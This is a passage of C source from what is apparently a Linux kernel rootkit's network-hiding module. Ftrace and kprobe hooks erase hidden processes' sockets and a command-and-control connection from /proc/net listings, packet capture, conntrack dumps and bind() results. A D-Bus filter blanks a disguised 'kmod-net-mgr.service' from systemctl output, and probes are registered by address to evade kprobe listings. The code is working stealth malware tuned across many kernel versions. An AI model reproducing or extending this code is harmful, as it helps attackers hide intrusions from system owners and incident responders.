    fpid = fown ? rcu_dereference(fown->pid) : NULL;
#else
    /* Older kernels embed the fown_struct directly. */
    fpid = rcu_dereference(filp->f_owner.pid);
#endif
    pid = fpid ? pid_vnr(fpid) : 0;
    rcu_read_unlock();
    if (pid <= 0)
        return false;
    return is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid);
}
/* KP-P4: /proc/net/netlink lists netlink sockets (portid, inode, uid).
 * A hidden process monitoring routes/uevents would leak there. Inode
 * test plus owner-pid test (see netlink_owner_hidden). */
static notrace asmlinkage long hooked_netlink_seq_show(struct seq_file *seq,
                                                       void *v)
{
    struct sock *sk = v;
    if (v == SEQ_START_TOKEN || !sk || (unsigned long)sk < PAGE_SIZE) {
        nch_scan_hidden_process_sockets(); /* fresh inode table, see packet */
        return orig_netlink_seq_show(seq, v);
    }
    if (packet_sock_hidden(sk) || netlink_owner_hidden(sk))
        return 0;
    return orig_netlink_seq_show(seq, v);
}

/* F15: D-Bus filter kretprobe for systemctl list-units on <4.17 targets.
 *
 * sys_recvmsg(int fd, struct user_msghdr __user *msg, unsigned flags).
 * entry_handler saves fd + msghdr pointer; ret_handler navigates the iov,
 * copies the buffer and applies nch_filter_dbus_msg.
 *
 * Runs in kretprobe trampoline context (preempt disabled) — use GFP_ATOMIC.
 * copy_from_user/copy_to_user are safe on x86: no sleeping, extable handles
 * faults. sockfd_lookup does only atomic refcount operations here. */
struct dbus_kret_data {
    int fd;
    struct user_msghdr __user *umsg;
    bool do_filter;
};

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct kretprobe nch_dbus_rp;
static bool nch_dbus_rp_on;
#endif

static int dbus_recvmsg_entry(struct kretprobe_instance *ri,
                               struct pt_regs *regs)
{
    struct dbus_kret_data *d = (struct dbus_kret_data *)ri->data;
    char comm[TASK_COMM_LEN];

    /* Only pay the cost for systemctl processes. */
    get_task_comm(comm, current);
    if (strncmp(comm, "systemctl", 9) != 0) {
        d->do_filter = false;
        return 0;
    }
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
    /* __x64_sys_recvmsg(const struct pt_regs *regs): the kretprobe entry
     * regs->di is the syscall pt_regs pointer, not the fd. */
    {
        struct pt_regs *sr = (struct pt_regs *)regs->di;
        if (!sr) {
            d->do_filter = false;
            return 0;
        }
        d->fd   = (int)sr->di;
        d->umsg = (struct user_msghdr __user *)sr->si;
    }
#else
    d->fd        = (int)regs->di;
    d->umsg      = (struct user_msghdr __user *)regs->si;
#endif
    d->do_filter = true;
    return 0;
}

static int dbus_recvmsg_ret(struct kretprobe_instance *ri,
                              struct pt_regs *regs)
{
    struct dbus_kret_data *d = (struct dbus_kret_data *)ri->data;
    long ret = (long)regs->ax;
    struct socket *sock;
    int err;
    struct user_msghdr kmsg;
    struct iovec iov;
    unsigned char *kbuf;

    /* Skip if not systemctl, nothing received, or message suspiciously large. */
    if (!d->do_filter || ret <= 0 || ret > 131072)
        return 0;

    err = 0;
    sock = sockfd_lookup(d->fd, &err);
    if (!sock)
        return 0;

    /* D-Bus lives on AF_UNIX sockets only. */
    if (sock->sk->sk_family != AF_UNIX) {
        sockfd_put(sock);
        return 0;
    }
    sockfd_put(sock);

    /* Navigate msghdr → first iov → data buffer.  kretprobe context has
     * preemption disabled: disable page faults around every user access. */
    pagefault_disable();
    if (!d->umsg || copy_from_user(&kmsg, d->umsg, sizeof(kmsg)) != 0) {
        pagefault_enable();
        return 0;
    }
    if (kmsg.msg_iovlen < 1 || !kmsg.msg_iov) {
        pagefault_enable();
        return 0;
    }
    if (copy_from_user(&iov, kmsg.msg_iov, sizeof(iov)) != 0) {
        pagefault_enable();
        return 0;
    }
    pagefault_enable();
    if (!iov.iov_base || iov.iov_len == 0)
        return 0;
    /* Never read past the first iovec; a multi-iov D-Bus message is left
     * untouched (fail open) instead of copying ret bytes from iov_base. */
    if (iov.iov_len < (size_t)ret)
        return 0;

    kbuf = kmalloc(ret, GFP_ATOMIC);
    if (!kbuf)
        return 0;

    pagefault_disable();
    if (copy_from_user(kbuf, iov.iov_base, ret)) {
        pagefault_enable();
        kfree(kbuf);
        return 0;
    }
    pagefault_enable();

    if (nch_filter_dbus_msg(kbuf, ret)) {
        pagefault_disable();
        (void)copy_to_user(iov.iov_base, kbuf, ret);
        pagefault_enable();
    }

    kfree(kbuf);
    return 0;
}

/* Any socket created by a hidden task (or hidden child) must invalidate the
 * socket-inode scan cache: prctl hide-time scan runs before the hidden
 * process opens its sockets (C28 does exactly this). Bump the generation so
 * the next readlink/seq/audit read rescans immediately instead of waiting
 * out the throttle. */
static notrace bool nch_current_task_hidden(void)
{
    int pid = READ_ONCE(current->pid);
    int tgid = READ_ONCE(current->tgid);
    return is_hidden_pid(pid) || is_hidden_pid(tgid) ||
           is_child_pid(pid) || is_child_pid(tgid);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct file *(*orig_sock_alloc_file)(struct socket *, int, const char *);
static notrace struct file *hooked_sock_alloc_file(struct socket *sock,
                                                    int flags,
                                                    const char *dname)
{
    struct file *f = orig_sock_alloc_file(sock, flags, dname);
    if (f && nch_current_task_hidden())
        nch_bump_socket_scan_gen();
    return f;
}

static struct ftrace_hook hooks[] = {
    HOOK("sock_alloc_file", hooked_sock_alloc_file, &orig_sock_alloc_file),
    HOOK("tcp4_seq_show", hooked_tcp4_seq_show, &orig_tcp4_seq_show),
    HOOK("tcp6_seq_show", hooked_tcp6_seq_show, &orig_tcp6_seq_show),
    HOOK("udp4_seq_show", hooked_udp4_seq_show, &orig_udp4_seq_show),
    HOOK("udp6_seq_show", hooked_udp6_seq_show, &orig_udp6_seq_show),
    HOOK("tpacket_rcv", hooked_tpacket_rcv, &orig_tpacket_rcv),
    HOOK("packet_rcv", hooked_packet_rcv, &orig_packet_rcv),
    HOOK("ctnetlink_dump_table", hooked_ctnetlink_dump_table,
                                    &orig_ctnetlink_dump_table),
    /* inet_hashinfo lookup sides: open_sock() is where a TCP socket enters
     * tcp_hashinfo, close_sock() where it leaves (net/ipv4/inet_hashtables.c).
     * Optional like the rest: absent symbol = no accounting, never a crash. */
    HOOK("__inet_hash", hooked_inet_open_sock, &orig_inet_open_sock),
    HOOK("inet_unhash", hooked_inet_close_sock, &orig_inet_close_sock),
    HOOK("__x64_sys_bind", hooked_inet_bind, &orig_inet_bind),
    HOOK("__ia32_sys_bind", hooked_inet_bind32, &orig_inet_bind32),
    HOOK("unix_seq_show", hooked_unix_seq_show, &orig_unix_seq_show),
    /* KP-P1: AF_PACKET rows of hidden sockets vanish from /proc/net/packet. */
    HOOK("packet_seq_show", hooked_packet_seq_show, &orig_packet_seq_show),
    /* KP-P2: SOCK_RAW rows vanish from /proc/net/raw (one cb for v4+v6). */
    HOOK("raw_seq_show", hooked_raw_seq_show, &orig_raw_seq_show),
    /* KP-P3: ping-socket rows vanish from /proc/net/icmp{,6}. The show
     * callbacks are ping_v4_seq_show / ping_v6_seq_show — no symbol named
     * icmp_seq_show exists on any supported kernel (resolve failed -ENOENT
     * on 6.8, matrix hosted@9090639), so the old entry silently never
     * armed and C34 was vacuous wherever ping sockets were creatable. */
    HOOK("ping_v4_seq_show", hooked_icmp_seq_show, &orig_icmp_seq_show),
    HOOK("ping_v6_seq_show", hooked_icmp_seq_show, &orig_icmp_seq_show),
    /* KP-P4: netlink-socket rows vanish from /proc/net/netlink. */
    HOOK("netlink_seq_show", hooked_netlink_seq_show,
         &orig_netlink_seq_show),
};
#else
/* <4.17 kprobe backend: sock_alloc_file pre-handler only bumps the scan
 * generation when a hidden task creates a socket; the actual inode walk
 * stays on the read path. */
static notrace int hook_sock_alloc_file_kp(struct pt_regs *regs)
{
    (void)regs;
    if (nch_current_task_hidden())
        nch_bump_socket_scan_gen();
    return 0;
}

/* v8.8 (N1): <4.17 kprobe NCH_KPRE backend.
 *
 * tcp4/6_seq_show, udp4/6_seq_show take (struct seq_file *seq, void *v)
 * — regs->di=seq, regs->si=v. The 'v' parameter is either
 * SEQ_START_TOKEN (1UL) or a 'struct sock *'. If the sock matches our
 * C2 connection, skip the entry (NCH_HIDE_ZERO → caller sees 0
 * = "entry written, continue" → proc/net/tcp never emits the line).
 *
 * No sleeping, no user-space copies — only struct-field reads on a
 * kernel sock pointer already reference-counted by the seq_file walk.
 * Safe from INT3/kprobe pre_handler context (preempt disabled).
 */
static int hook_tcp4_seq_show_kp(struct pt_regs *regs)
{
    /* C90 (gnu89 on 3.10/4.4): all declarations before the first
     * statement. Same sl renumbering as the ftrace backend: the iterator
     * already ++st->num for this hidden entry; decrement so the next
     * visible line keeps the sequence contiguous (matrix 50600858474
     * caught the missing kprobe-side fix as a C13 gap on 3.10/4.4).
     * regs->di = seq (first show arg); seq->private is the
     * tcp_iter_state on every supported kernel. No sleeping here:
     * pre_handler runs with preempt disabled. */
    void *v = (void *)regs->si;
    struct seq_file *seq = (struct seq_file *)regs->di;
    struct tcp_iter_state *st;
    struct sock *sk = v;
    bool hide;

    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE)
        return 0;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,4,0)
    if (unlikely(sk->sk_state == TCP_NEW_SYN_RECV))
        return 0;
#else
    {
        struct tcp_iter_state *sti = seq->private;
        if (sti && sti->state == TCP_SEQ_STATE_OPENREQ)
            return 0;
    }
#endif
    if (unlikely(sk->sk_state == TCP_TIME_WAIT))
        hide = should_hide_twsk(sk);
    else
        hide = should_hide_sock(sk);
    if (hide) {
        st = seq->private;
        if (st && st->num > 0)
            st->num--;
        return NCH_HIDE_ZERO;
    }
    return 0;
}

static int hook_tcp6_seq_show_kp(struct pt_regs *regs)
{
    /* C90: declarations first; tcp6 shares tcp_seq_start/next/stop with
     * tcp4, so seq->private is the same tcp_iter_state (see
     * hook_tcp4_seq_show_kp). */
    void *v = (void *)regs->si;
    struct seq_file *seq = (struct seq_file *)regs->di;
    struct tcp_iter_state *st;
    struct sock *sk = v;
    bool hide;

    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE)
        return 0;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,4,0)
    if (unlikely(sk->sk_state == TCP_NEW_SYN_RECV))
        return 0;
#else
    {
        struct tcp_iter_state *sti = seq->private;
        if (sti && sti->state == TCP_SEQ_STATE_OPENREQ)
            return 0;
    }
#endif
    if (unlikely(sk->sk_state == TCP_TIME_WAIT))
        hide = should_hide_twsk(sk);
    else
        hide = should_hide_sock(sk);
    if (hide) {
        st = seq->private;
        if (st && st->num > 0)
            st->num--;
        return NCH_HIDE_ZERO;
    }
    return 0;
}

static int hook_udp4_seq_show_kp(struct pt_regs *regs)
{
    void *v = (void *)regs->si;
    struct sock *sk = v;
    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE)
        return 0;
    return should_hide_sock(sk) ? NCH_HIDE_ZERO : 0;
}

static int hook_udp6_seq_show_kp(struct pt_regs *regs)
{
    void *v = (void *)regs->si;
    struct sock *sk = v;
    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE)
        return 0;
    return should_hide_sock(sk) ? NCH_HIDE_ZERO : 0;
}

/* P6 phase 4: unix_seq_show on the kprobe backend. Same shape as the
 * tcp/udp handlers: the C-ABI second arg (regs->si) IS the struct
 * sock * on <4.17, and NCH_HIDE_ZERO redirects the entry to the
 * retq/ax=0 gadget so the row is never rendered. unix_sock_is_hidden
 * (bound path + peer path, abstract-namespace prefix rules) is the
 * same decision the ftrace tier makes. */
static int hook_unix_seq_show_kp(struct pt_regs *regs)
{
    void *v = (void *)regs->si;
    struct sock *sk = v;

    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE)
        return 0;
    return unix_sock_is_hidden(sk) ? NCH_HIDE_ZERO : 0;
}
/* KP-P1 kprobe backend: packet_seq_show(seq, v) — v in si (arg 2 of
 * seq_show(seq, v); reading dx read garbage and packet_sock_hidden
 * dereferenced it — kernel NULL deref on CentOS7 3.10, matrix
 * ba33cd5 cell 6). Skip the original for a hidden-socket inode so the
 * row is never rendered. Same hlist_node-vs-sock distinction as the
 * ftrace variant: af_packet passes &sk->sk_node, so derive the sock
 * with hlist_entry first. */
static int hook_packet_seq_show_kp(struct pt_regs *regs)
{
    void *v = (void *)regs->si;

    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE) {
        /* The inode table is a snapshot taken when a process hid itself;
         * sockets opened AFTER that would leak until the next audit
         * message refreshes the table. Every /proc/net read is rare
         * enough that one re-scan per reader walk is cheap insurance —
         * same refresh the ftrace backend does (matrix 50559643956 cell
         * 3.10: netlink/raw/packet leaked because the kprobe variants
         * skipped this refresh, so a socket created after prctl stayed
         * invisible to the inode test for the whole test window). */
        nch_scan_hidden_process_sockets();
        return 0;
    }
    return packet_sock_hidden(hlist_entry((struct hlist_node *)v,
                                          struct sock, sk_node))
        ? NCH_HIDE_ZERO : 0;
}
static int hook_raw_seq_show_kp(struct pt_regs *regs)
{
    void *v = (void *)regs->si;
    struct sock *sk = v;

    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE) {
        /* fresh inode table, see hook_packet_seq_show_kp */
        nch_scan_hidden_process_sockets();
        return 0;
    }
    if (packet_sock_hidden(sk) || netlink_owner_hidden(sk))
        return NCH_HIDE_ZERO;
    return 0;
}
/* KP-P3 kprobe backend: ping_v4/v6_seq_show(seq, v) — v in si (arg 2),
 * a struct sock * (ping_get_idx/ping_get_next return the sock
 * directly). dx was garbage: packet_sock_hidden dereferenced it. */
static int hook_icmp_seq_show_kp(struct pt_regs *regs)
{
    void *v = (void *)regs->si;
    struct sock *sk = v;

    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE) {
        /* fresh inode table, see hook_packet_seq_show_kp */
        nch_scan_hidden_process_sockets();
        return 0;
    }
    if (packet_sock_hidden(sk) || netlink_owner_hidden(sk))
        return NCH_HIDE_ZERO;
    return 0;
}
/* KP-P4 kprobe backend: netlink_seq_show(seq, v) — v in si (arg 2).
 * dx was garbage: packet_sock_hidden dereferenced it — kernel NULL
 * deref at 0x19 on CentOS7 3.10 (matrix ba33cd5 cell 6, serial log). */
static int hook_netlink_seq_show_kp(struct pt_regs *regs)
{
    void *v = (void *)regs->si;
    struct sock *sk = v;

    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE) {
        /* fresh inode table, see hook_packet_seq_show_kp */
        nch_scan_hidden_process_sockets();
        return 0;
    }
    if (packet_sock_hidden(sk) || netlink_owner_hidden(sk))
        return NCH_HIDE_ZERO;
    return 0;
}

/* P6 phase 7: inet_bind port-guard on the kprobe backend. C-ABI entry
 * args: fd=di, umymaddr=si, addrlen=dx (x64 and int-0x80 callers reach
 * the same sys_bind wrapper <4.17, like hiding_stat's stat family).
 * Decision mirrors nch_inet_bind_common: AF_INET/AF_INET6 + PORT +
 * port actually held by a hidden socket → -EADDRINUSE (mapped by the
 * new nch_skip_eaddrinuse gadget), otherwise pass. INT3-safe: the
 * sockaddr copy runs under pagefault_disable into a per-CPU buffer
 * (hiding_stat pattern; no GFP_KERNEL alloc), and nch_port_in_use only
 * takes spin_lock_bh — both non-sleeping. */
#define NCH_BIND_SA_BUF 128     /* sockaddr_in6 = 28 bytes */
static DEFINE_PER_CPU(char[NCH_BIND_SA_BUF], nch_bind_pcpu_buf);

static notrace int hook_inet_bind_kp(struct pt_regs *regs)
{
    struct sockaddr __user *uaddr = (struct sockaddr __user *)regs->si;
    int addrlen = (int)regs->dx;
    char *buf;
    unsigned short family;
    unsigned short port;

    if (!uaddr || addrlen < (int)sizeof(unsigned short))
        return 0;

    buf = this_cpu_ptr(nch_bind_pcpu_buf);
    pagefault_disable();
    if (copy_from_user(buf, uaddr, sizeof(struct sockaddr_in6)) != 0) {
        pagefault_enable();
        return 0;               /* fault: fail-open */
    }
    pagefault_enable();

    family = ((struct sockaddr *)buf)->sa_family;
    if (family == AF_INET) {
        if (addrlen < (int)sizeof(struct sockaddr_in))
            return 0;
        port = ntohs(((struct sockaddr_in *)buf)->sin_port);
    } else if (family == AF_INET6) {
        port = ntohs(((struct sockaddr_in6 *)buf)->sin6_port);
    } else {
        return 0;
    }

    if (port == PORT && nch_port_in_use(PORT))
        return -EADDRINUSE;
    return 0;
}

/* P6 phase 8: tpacket_rcv drop-only on the kprobe backend. C-ABI entry
 * args: skb=di, dev=si, pt=dx, orig_dev=cx. Same decision as
 * hooked_tpacket_rcv (hidden C2 IP/port in v4 or v6 headers) but
 * INT3-safe: NO skb_linearize (pskb_expand_head can sleep/alloc in a
 * context we do not own) — the header read only touches the linear
 * area (skb_headlen), and a nonlinear/truncated header fails open to
 * the original. A hit redirects to the caller with regs->ax =
 * NET_RX_DROP (NCH_HIDE_CUSTOM keeps the pre_handler's value), which
 * is exactly what the ftrace tier returns for a dropped packet. */
static notrace int hook_tpacket_rcv_kp(struct pt_regs *regs)
{
    struct sk_buff *skb = (struct sk_buff *)regs->di;
    struct iphdr *iph;
    struct ipv6hdr *ip6h;
    unsigned int linear, hdr_len;
    __be16 proto;

    if (!skb || (unsigned long)skb < PAGE_SIZE)
        return 0;

    linear = skb_headlen(skb);
    proto = skb->protocol;

    if (proto == htons(ETH_P_IP)) {
        if (linear < sizeof(struct iphdr) || skb->len < sizeof(struct iphdr))
            return 0;
        iph = ip_hdr(skb);
        if (is_hidden_ipv4(iph->daddr) || is_hidden_ipv4(iph->saddr))
            goto drop;
        hdr_len = iph->ihl * 4;
        if (iph->protocol == IPPROTO_TCP) {
            if (linear < hdr_len + sizeof(struct tcphdr) ||
                skb->len < hdr_len + sizeof(struct tcphdr))
                return 0;
            {
                struct tcphdr *tcph = (struct tcphdr *)((u8 *)iph + hdr_len);
                if ((is_hidden_port(ntohs(tcph->dest)) ||
                     is_hidden_port(ntohs(tcph->source))) &&
                    (is_hidden_ipv4(iph->saddr) || is_hidden_ipv4(iph->daddr)))
                    goto drop;
            }
        } else if (iph->protocol == IPPROTO_UDP) {
            if (linear < hdr_len + sizeof(struct udphdr) ||
                skb->len < hdr_len + sizeof(struct udphdr))
                return 0;
            {
                struct udphdr *udph = (struct udphdr *)((u8 *)iph + hdr_len);
                if (is_hidden_port(ntohs(udph->dest)) ||
                    is_hidden_port(ntohs(udph->source)))
                    goto drop;
            }
        }
    } else if (proto == htons(ETH_P_IPV6)) {
        if (linear < sizeof(struct ipv6hdr) || skb->len < sizeof(struct ipv6hdr))
            return 0;
        ip6h = ipv6_hdr(skb);
        if (is_hidden_ipv6(&ip6h->daddr) || is_hidden_ipv6(&ip6h->saddr))
            goto drop;
        if (ip6h->nexthdr == IPPROTO_TCP) {
            if (linear < sizeof(struct ipv6hdr) + sizeof(struct tcphdr) ||
                skb->len < sizeof(struct ipv6hdr) + sizeof(struct tcphdr))
                return 0;
            {
                struct tcphdr *tcph = (struct tcphdr *)((u8 *)ip6h + sizeof(*ip6h));
                if (is_hidden_port(ntohs(tcph->dest)) ||
                    is_hidden_port(ntohs(tcph->source)))
                    goto drop;
            }
        } else if (ip6h->nexthdr == IPPROTO_UDP) {
            if (linear < sizeof(struct ipv6hdr) + sizeof(struct udphdr) ||
                skb->len < sizeof(struct ipv6hdr) + sizeof(struct udphdr))
                return 0;
            {
                struct udphdr *udph = (struct udphdr *)((u8 *)ip6h + sizeof(*ip6h));
                if (is_hidden_port(ntohs(udph->dest)) ||
                    is_hidden_port(ntohs(udph->source)))
                    goto drop;
            }
        }
    }
    return 0;

drop:
    regs->ax = NET_RX_DROP;
    return NCH_HIDE_CUSTOM;
}

/* P6 phase 9: ctnetlink_dump_table on the kprobe backend. The ftrace
 * tier post-filters the skb the dump built; a kretprobe pair does the
 * same: entry saves skb (regs->di), the ret handler filters skb->data
 * over the returned length and skb_trims when anything was removed.
 * filter_conntrack_messages is non-sleeping (memcmp/memmove only) so
 * it is safe in the kretprobe trampoline context. regs->ax keeps the
 * original return — netlink consumes skb->len, which the trim fixed. */
struct ctnl_kret_data {
    struct sk_buff *skb;
};

static int ctnetlink_dump_entry(struct kretprobe_instance *ri,
                                 struct pt_regs *regs)
{
    struct ctnl_kret_data *d = (struct ctnl_kret_data *)ri->data;

    d->skb = (struct sk_buff *)regs->di;
    return 0;
}

static int ctnetlink_dump_ret(struct kretprobe_instance *ri,
                               struct pt_regs *regs)
{
    struct ctnl_kret_data *d = (struct ctnl_kret_data *)ri->data;
    long ret = (long)regs->ax;
    long new_len;

    if (ret > 0 && d->skb && d->skb->data) {
        new_len = filter_conntrack_messages(d->skb->data, ret);
        if (new_len > 0 && new_len < ret)
            skb_trim(d->skb, (unsigned int)new_len);
    }
    return 0;
}

/* Kprobe tier (<4.17): a pre-handler cannot call the original, so the
 * accounting runs on the entry itself. __inet_hash has already linked the
 * socket by the time the pre-handler sees it (the hide decision reads only
 * bound address/port), and inet_unhash releases the same key. Same guards
 * as the seq_show pre-handler and the ftrace-tier pair. */
static int hook_inet_hash_kp(struct pt_regs *regs)
{
    struct sock *sk = (struct sock *)regs->di;

    if (!sk)
        return 0;
    if (sk->sk_family != AF_INET && sk->sk_family != AF_INET6)
        return 0;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,4,0)
    if (sk->sk_state == TCP_NEW_SYN_RECV)
        return 0;
#endif
    if (sk->sk_state == TCP_TIME_WAIT)
        return 0;
    if (should_hide_sock(sk))
        nch_hidden_tcp_sock_acquire(sk);
    return 0;
}
static int hook_inet_unhash_kp(struct pt_regs *regs)
{
    struct sock *sk = (struct sock *)regs->di;

    if (sk)
        nch_hidden_tcp_sock_release(sk);
    return 0;
}
/* 3.10/4.x: an established socket transitioning to TIME_WAIT goes through
 * tcp_time_wait()/__inet_twsk_hashdance() and does not call inet_unhash(),
 * so the inet_unhash release hook alone leaves stale tracker entries for
 * hidden connections (armed-from-initrd battery-armed: e2e/update/
 * regression left +2 v4/+2 v6 counts before C51). Release here too; the
 * table lookup is idempotent, so double release is harmless. */
static int hook_tcp_time_wait_kp(struct pt_regs *regs)
{
    struct sock *sk = (struct sock *)regs->di;

    if (sk)
        nch_hidden_tcp_sock_release(sk);
    return 0;
}
/* 3.10 established sockets enter via __inet_hash_nolisten (called directly
 * from inet_hash_connect), which never passes inet_hash. Same sock-arg
 * register and same guards as inet_hash. */
static int hook_inet_hash_nolisten_kp(struct pt_regs *regs)
{
    return hook_inet_hash_kp(regs);
}

#if LINUX_VERSION_CODE < KERNEL_VERSION(5,0,0)
/* Pre-arm hidden IPv4 listeners (e.g. a loopback SMTP daemon bound to the
 * C2 IP before the module loaded) never pass inet_hash/__inet_hash_nolisten,
 * so the per-sock counter would miss them while sockstat's inuse still
 * counts them and their rows are hidden. On 3.10/4.x the listening table is
 * listening_hash[INET_LHTABLE_SIZE] of hlist_nulls_head buckets
 * (INIT_HLIST_NULLS_HEAD in inet_hashinfo_init, verified in v3.10/v4.4
 * net/ipv4/inet_hashtables.c), so the kernel's own sk_nulls_for_each_rcu
 * walk is exact. AF_INET only: sockstat TCP inuse is v4-only. 5.x+ layouts
 * differ (lhash2, union heads, distro backports) and are deliberately not
 * walked. Runs once at init in process context, AFTER the hooks are
 * installed, so a listener closed during init is still released by the
 * inet_unhash hook. */
static notrace void nch_seed_hidden_listeners(void)
{
    struct inet_hashinfo *h = (struct inet_hashinfo *)resolve_sym("tcp_hashinfo");
    int i;

    if (!h)
        return;
    rcu_read_lock();
    for (i = 0; i < INET_LHTABLE_SIZE; i++) {
        struct sock *sk;
        struct hlist_nulls_node *node;
        sk_nulls_for_each_rcu(sk, node, &h->listening_hash[i].head) {
            if ((sk->sk_family == AF_INET || sk->sk_family == AF_INET6) &&
                sk->sk_state == TCP_LISTEN && should_hide_sock(sk))
                nch_hidden_tcp_sock_acquire(sk);
        }
    }
    rcu_read_unlock();
}
#endif

static struct ftrace_hook hooks[] = {
    HOOK("sock_alloc_file", hook_sock_alloc_file_kp, NULL),
    /* 3.10's __inet_hash is static (absent from kallsyms); the exported
     * wrapper inet_hash(sk) is the kprobe-tier entry point on every
     * supported kernel and takes the sock as its first argument. */
    HOOK("inet_hash", hook_inet_hash_kp, NULL),
    HOOK("__inet_hash_nolisten", hook_inet_hash_nolisten_kp, NULL),
    /* 3.10/4.x IPv6 TCP hashes through __inet6_hash (net/ipv6/
     * inet6_hashtables.c), not inet_hash; hook both spellings when
     * present so AF_INET6 hidden sockets reach the v6 counter. */
    HOOK("__inet6_hash", hook_inet_hash_kp, NULL),
    HOOK("inet6_hash", hook_inet_hash_kp, NULL),
    HOOK("inet_unhash", hook_inet_unhash_kp, NULL),
    HOOK("tcp_time_wait", hook_tcp_time_wait_kp, NULL),
    HOOK("tcp4_seq_show", hook_tcp4_seq_show_kp, NULL),
    HOOK("tcp6_seq_show", hook_tcp6_seq_show_kp, NULL),
    HOOK("udp4_seq_show", hook_udp4_seq_show_kp, NULL),
    HOOK("udp6_seq_show", hook_udp6_seq_show_kp, NULL),
    HOOK("unix_seq_show", hook_unix_seq_show_kp, NULL),
    HOOK("packet_seq_show", hook_packet_seq_show_kp, NULL),
    HOOK("raw_seq_show", hook_raw_seq_show_kp, NULL),
    HOOK("ping_v4_seq_show", hook_icmp_seq_show_kp, NULL),
    HOOK("ping_v6_seq_show", hook_icmp_seq_show_kp, NULL),
    HOOK("netlink_seq_show", hook_netlink_seq_show_kp, NULL),
    HOOK("sys_bind", hook_inet_bind_kp, NULL),
    HOOK("tpacket_rcv", hook_tpacket_rcv_kp, NULL),
    HOOK("packet_rcv", hook_tpacket_rcv_kp, NULL),
    KHOOK_KRET("ctnetlink_dump_table", ctnetlink_dump_entry, ctnetlink_dump_ret,
               sizeof(struct ctnl_kret_data)),
    /* F15: D-Bus filter — blank kmod-net-mgr.service from systemctl output. */
    KHOOK_KRET("__x64_sys_recvmsg", dbus_recvmsg_entry, dbus_recvmsg_ret,
               sizeof(struct dbus_kret_data)),
};
#endif

notrace int hiding_tcp_init(void)
{
    init_cached_ip();
    (void)nch_dbus_svc();  /* SMP: pre-decode "kmod-net-mgr.service" at init */
    
    /* Optional: symbol coverage differs per kernel (6.1 lacks
     * ctnetlink_dump_table, 6.4+ lacks tcp4_seq_show). Partial install is
     * fine — the rest of the toolkit must still come up. */
    fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
    nch_sockstat_hooks_install();
    nch_seed_hidden_udp_sockets();
#if LINUX_VERSION_CODE < KERNEL_VERSION(5,0,0)
    nch_seed_hidden_listeners();
#endif

    /* Non-fatal: /proc/net/tcp hiding still works if these fail.
     * Register by resolved address (not symbol_name): /sys/kernel/debug/
     * kprobes/list would otherwise print the symbol names and expose the
     * netlink hiding. */
    {
        unsigned long a = (unsigned long)resolve_sym("netlink_dump");
        if (a) {
            nch_nl_dump_rp.kp.symbol_name = NULL;
            nch_nl_dump_rp.kp.addr = (kprobe_opcode_t *)a;
        }
        a = (unsigned long)resolve_sym("netlink_unicast");
        if (a) {
            nch_nl_uni_kp.symbol_name = NULL;
            nch_nl_uni_kp.addr = (kprobe_opcode_t *)a;
        }
    }
    {
        /* Register both names for the tracefs line filters
         * (sd_is_hooked_symbol): kprobe_profile/kallsyms print
         * 'netlink_dump+0x...' for addr-only probes. */
        unsigned long a = (unsigned long)nch_nl_dump_rp.kp.addr;
        if (a)
            sd_protect_addr_named(a, "netlink_dump");
    }
    if (register_kretprobe(&nch_nl_dump_rp) == 0)
        nch_nl_dump_rp_on = true;
    if (register_kprobe(&nch_nl_uni_kp) == 0)
        nch_nl_uni_on = true;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
    /* F15 on the ftrace tier: the ftrace backend has no kretprobe table,
     * so register the D-Bus recvmsg filter directly. __x64_sys_recvmsg
     * takes a pt_regs pointer; dbus_recvmsg_entry dereferences it. */
    {
        unsigned long a = (unsigned long)resolve_sym("__x64_sys_recvmsg");
        if (a) {
            nch_dbus_rp.kp.symbol_name = NULL;
            nch_dbus_rp.kp.addr = (kprobe_opcode_t *)a;
            nch_dbus_rp.entry_handler = dbus_recvmsg_entry;
            nch_dbus_rp.handler = dbus_recvmsg_ret;
            nch_dbus_rp.data_size = sizeof(struct dbus_kret_data);
            nch_dbus_rp.maxactive = 256;
            if (register_kretprobe(&nch_dbus_rp) == 0)
                nch_dbus_rp_on = true;
        }
    }
#endif
    return 0;
}

notrace void hiding_tcp_exit(void)
{
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
    if (nch_dbus_rp_on) {
        unregister_kretprobe(&nch_dbus_rp);
        nch_dbus_rp_on = false;
    }
#endif
    if (nch_nl_dump_rp_on) {
        unregister_kretprobe(&nch_nl_dump_rp);
        if (nch_nl_dump_rp.nmissed)
            pr_warn("net: netlink_dump kretprobe missed %u\n",
                    nch_nl_dump_rp.nmissed);
        nch_nl_dump_rp_on = false;
    }
    if (nch_nl_uni_on) {
        unregister_kprobe(&nch_nl_uni_kp);
        nch_nl_uni_on = false;
    }
    nch_sockstat_hooks_remove();
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
